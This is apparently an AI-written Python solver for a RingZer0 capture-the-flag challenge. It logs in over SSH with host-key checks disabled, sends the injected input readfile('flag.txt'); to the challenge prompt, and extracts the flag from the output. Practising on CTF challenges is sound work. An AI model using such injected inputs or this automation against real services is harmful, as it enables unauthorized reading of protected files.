#!/usr/bin/env python3
import os
import pty
import re
import select
import secrets
import sys
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10223
USER = "level1"
PASSWORD = "level1"
PAYLOAD = "readfile('flag.txt');"


def read_until(fd, needles, timeout=20):
    end = time.time() + timeout
    buf = b""
    while time.time() < end:
        r, _, _ = select.select([fd], [], [], 0.2)
        if not r:
            continue
        chunk = os.read(fd, 4096)
        if not chunk:
            break
        buf += chunk
        text = buf.decode("utf-8", "replace")
        if any(n in text for n in needles):
            return text
    return buf.decode("utf-8", "replace")


def send(fd, line):
    os.write(fd, (line + "\r").encode())


def main():
    nonce = "codex_nonce_" + secrets.token_hex(8)
    cmd = [
        "ssh",
        "-o",
        "StrictHostKeyChecking=no",
        "-o",
        "UserKnownHostsFile=/dev/null",
        "-o",
        "PreferredAuthentications=password",
        "-p",
        str(PORT),
        f"{USER}@{HOST}",
    ]
    pid, master = pty.fork()
    if pid == 0:
        os.execvp(cmd[0], cmd)
    text = read_until(master, ["password:", "yes/no"], 20)
    if "yes/no" in text:
        send(master, "yes")
        text += read_until(master, ["password:"], 10)
    if "password:" not in text:
        print(text)
        os.kill(pid, 9)
        return 2
    time.sleep(0.2)
    send(master, PASSWORD)
    banner = read_until(master, ["Your input:"], 20)
    send(master, PAYLOAD)
    output = read_until(master, ["Your input:"], 20)
    send(master, "exit")
    try:
        os.kill(pid, 15)
    except ProcessLookupError:
        pass

    print(f"NONCE={nonce}")
    print(f"PAYLOAD={PAYLOAD}")
    print("OUTPUT_BEGIN")
    print(output)
    print("OUTPUT_END")
    match = re.search(r"FLAG-[A-Za-z0-9]+|RINGZER0CTF\\{[^\\r\\n}]+\\}", output)
    if not match:
        return 1
    print(f"FLAG={match.group(0)}")
    print(f"REPRODUCED_NONCE={nonce}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
